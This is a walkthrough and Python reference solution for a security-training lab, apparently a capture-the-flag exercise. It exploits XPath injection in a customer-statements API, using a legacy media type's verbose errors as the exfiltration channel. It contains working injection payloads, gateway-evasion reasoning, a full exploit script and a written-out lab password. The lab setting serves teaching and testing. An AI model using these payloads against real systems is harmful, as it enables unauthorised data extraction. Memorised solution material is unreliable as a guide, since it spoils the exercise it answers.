# REST-VH-02 · Retired statements: errors only for the old media type

**Goal:** read the per-reset lender reference of Treasury's factoring agreement FA-2026-03.
**Engine:** JDK 21.0.13 JAXP, XPath 1.0. **API:** `GET http://127.0.0.1:8780/api/v2/customers/{id}/statements?from=`.
**Why Very Hard:** layered defences (a gateway rule set and a 96-character limit), a quirk to identify first (the
JAXP error text and expression limits, and an amount parser that only echoes values that are not numbers) and an
unusual way in (the old media type in the `Accept` header).

1. Get a token as `jordan.reyes`:

   ```bash
   TOKEN=$(curl -s -H 'Content-Type: application/xml' --data '<tokenRequest><username>jordan.reyes</username><password>NexaCorp!2026</password></tokenRequest>' http://127.0.0.1:8780/api/auth/token | sed -E 's/.*token="([^"]+)".*/\1/')
   ```

2. Read the operation in `/api/v2/openapi.json`: `GET /customers/{id}/statements` answers `application/json` and
   `application/vnd.nexacorp.v1+json` ("Clients released before app 5.0 request the v1 media type"). Load a statement:

   ```http
   GET /api/v2/customers/C-20402/statements?from=2026 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Accept: application/json
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" 'http://127.0.0.1:8780/api/v2/customers/C-20402/statements?from=2026'
   ```

   Five invoices of Fennwick Bakeries from 2026, each with `invoice`, `issued`, `amount` and `status`, and their
   `total`.
3. Add a quote: `from=2026'`. JSON clients get `500 {"error": {"code": "internal", "message": "The statement could
   not be produced."}}`. Ask for the old media type instead:

   ```http
   GET /api/v2/customers/C-20402/statements?from=2026%27 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Accept: application/vnd.nexacorp.v1+json
   ```

   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" -H 'Accept: application/vnd.nexacorp.v1+json' 'http://127.0.0.1:8780/api/v2/customers/C-20402/statements?from=2026%27'
   ```

   The old handler answers with its framework's error body: `"exception": "javax.xml.xpath.XPathExpressionException"`,
   `"message": "javax.xml.transform.TransformerException: misquoted literal... expected single quote!"`. That is the
   JDK's XPath compiler (JAXP), and from sits in a single-quoted literal.
4. Map the defences. `from=2026' or '1'='1` gets `403 request_blocked` ("The request was blocked by the API
   gateway's security rules."); so do `and`, `|`, `//` and `concat(`. A from longer than 96 characters gets `400`
   ("from is limited to 96 characters."). Eleven nested parentheses, `2026')][(((((((((((1)))))))))))][not(.='`,
   get `JAXP0801001: the compiler encountered an XPath expression containing '11' groups that exceeds the '10' limit
   set by 'FEATURE_SECURE_PROCESSING'`: JAXP with its default limits (10 groups, 100 operators).
5. Work out the query's shape. `2026')][not(.='` gives the same five lines as `2026`, so the value closes a
   function call and a predicate: `…[starts-with(<something>,'2026')][not(.='')]`. The trailing `[not(.='` is the
   usual way to absorb the query's own `')]`. The selected nodes are the amounts, and each one goes through
   `Double.parseDouble`: `2026')]/parent::*[not(.='` gives an empty statement (the parents are the invoice
   elements, which have no text), and a selected node that is not a number is quoted in the v1 error. For example
   `2026')]/ancestor::crm/finance/factoring[not(.='` (47 characters) gives
   `NumberFormatException: For input string: "… UK trade receivables, invoices under 120 days …"`: the factoring
   data is there, and the path can continue from an amount attribute. The query is
   `…/invoice/@amount[starts-with(../@issued,'{from}')]`.
6. A union is refused, so continue the path instead. From an amount attribute, `ancestor::crm` is the document
   element, and the rest is an ordinary path to the agreement's `reference` attribute. The trailing `[not(.='`
   absorbs the query's own `')]`. The payload is 86 characters, one group short of nothing:

   ```http
   GET /api/v2/customers/C-20402/statements?from=2026%27%29%5D%2Fancestor%3A%3Acrm%2Ffinance%2Ffactoring%2Fagreement%5B%40id%3D%27FA-2026-03%27%5D%2F%40reference%5Bnot%28.%3D%27 HTTP/1.1
   Host: 127.0.0.1:8780
   Authorization: Bearer <token>
   Accept: application/vnd.nexacorp.v1+json
   ```

   ```bash
   curl -s -G -H "Authorization: Bearer $TOKEN" -H 'Accept: application/vnd.nexacorp.v1+json' \
        --data-urlencode "from=2026')]/ancestor::crm/finance/factoring/agreement[@id='FA-2026-03']/@reference[not(.='" http://127.0.0.1:8780/api/v2/customers/C-20402/statements
   ```

   The query becomes
   `/crm/customers/customer[@id='C-20402']/billing/invoices/invoice/@amount[starts-with(../@issued,'2026')]/ancestor::crm/finance/factoring/agreement[@id='FA-2026-03']/@reference[not(.='')]`,
   which selects one node: the reference. The answer is `500` with
   `"exception": "java.lang.NumberFormatException", "message": "For input string: \"FAC-…\""`. That is the
   reference; the lab is solved. (from must still match an invoice: with `x')]…` the path starts from no amounts and
   the statement is simply empty.)
7. The patched build accepts only a year or a month in from and binds it: the same request gets
   `400 {"error": {"code": "invalid_request", "message": "from must be a year (2026) or a month (2026-03)."}}`.

## Solution script

The complete solution, Python 3 standard library only. Run it against your range with `python3 solution.py --url http://127.0.0.1:8780 --password '<lab account password>'` (the password is on the dashboard's Accounts page). It prints one JSON line when it worked.

```python
#!/usr/bin/env python3
"""REST-VH-02 reference solution: customer statements, verbose errors only for the old media type.

1. Sign in to the API as jordan.reyes (POST /api/auth/token).
2. Read /api/v2/openapi.json: GET /customers/{id}/statements answers application/json and a second media type,
   application/vnd.nexacorp.v1+json, which old app releases still request.
3. A quote in from= gives a generic 500 with JSON, but the old handler's exception and message with the v1 media
   type: the error is the channel. The API gateway refuses `or`, `and`, `|`, `//` and concat(, and from is limited
   to 96 characters.
4. Continue the location path instead of adding a union: close the predicate, climb from the amount attribute with
   ancestor::crm and select the factoring agreement's reference. The amount parser fails on it and the v1 error
   message quotes it.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import html
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "REST-VH-02"
USERNAME = "jordan.reyes"
CUSTOMER = "C-20402"                       # any customer id works: the predicate is closed straight away
AGREEMENT = "FA-2026-03"                   # Treasury's factoring agreement named in the objective
PAYLOAD = "2026')]/ancestor::crm/finance/factoring/agreement[@id='" + AGREEMENT + "']/@reference[not(.='"


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Api:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None

    def call(self, method, path, body=None, content_type=None, accept="application/json"):
        headers = {"Accept": accept}
        if self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=20) as resp:
                return resp.status, resp.headers.get("Content-Type", ""), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.headers.get("Content-Type", ""), err.read().decode("utf-8", "replace")
        except (urllib.error.URLError, OSError) as err:
            finish(False, reason=f"cannot reach {self.base}: {getattr(err, 'reason', err)}")


def as_json(text):
    try:
        return json.loads(text)
    except ValueError:
        return {}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    api = Api(args.url)

    # 1. An API token for the employee account.
    status, _, text = api.call("POST", "/api/auth/token",
                               f"<tokenRequest><username>{USERNAME}</username>"
                               f"<password>{html.escape(args.password)}</password></tokenRequest>",
                               "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"API sign-in failed (HTTP {status})")
    api.token = token.group(1)
    log(f"API token for {USERNAME}")

    # 2. The OpenAPI description lists a second media type for the statements.
    status, _, text = api.call("GET", "/api/v2/openapi.json")
    doc = as_json(text)
    operation = ((doc.get("paths") or {}).get("/customers/{id}/statements") or {}).get("get") or {}
    content = ((operation.get("responses") or {}).get("200") or {}).get("content") or {}
    legacy = next((t for t in content if t != "application/json"), None)
    if not legacy:
        finish(False, reason="the statements operation documents no second media type")
    log(f"statements also answer {legacy}")
    path = f"/api/v2/customers/{CUSTOMER}/statements?from="

    def statement(value, accept):
        status, ctype, text = api.call("GET", path + urllib.parse.quote(value, safe=""), accept=accept)
        return status, ctype, as_json(text)

    status, _, body = statement("2026", "application/json")
    if status != 200 or not isinstance(body.get("lines"), list):
        finish(False, reason=f"the statement does not load (HTTP {status})")
    log(f"{len(body['lines'])} invoice(s) from 2026, total {body.get('total')}")

    # 3. The error channel: generic for JSON, the old handler's exception for the v1 media type.
    status, _, body = statement("2026'", "application/json")
    log(f"from=2026' with JSON: HTTP {status} {json.dumps(body)[:100]}")
    status, ctype, body = statement("2026'", legacy)
    if status != 500 or "exception" not in body:
        finish(False, reason=f"no verbose error for the v1 media type (HTTP {status}: {json.dumps(body)[:160]})")
    log(f"from=2026' with {legacy}: {body.get('exception')}: {body.get('message')}")
    status, _, body = statement("2026' or '1'='1", legacy)
    log(f"`or` is refused at the gateway: HTTP {status} {(body.get('error') or {}).get('code')}")

    # 4. Continue the path from the amount attribute to the agreement's reference (86 characters).
    log(f"from={PAYLOAD} ({len(PAYLOAD)} characters)")
    status, ctype, body = statement(PAYLOAD, legacy)
    found = re.search(r'For input string: "([^"]*)"', str(body.get("message") or ""))
    if status != 500 or not found:
        finish(False, reason=f"the payload did not reach the error message (HTTP {status}: "
                             f"{json.dumps(body)[:160]})")
    reference = found.group(1)
    log(f"{body.get('exception')}: {body.get('message')}")
    finish(True, factoring_reference=reference, agreement=AGREEMENT)


if __name__ == "__main__":
    main()
```
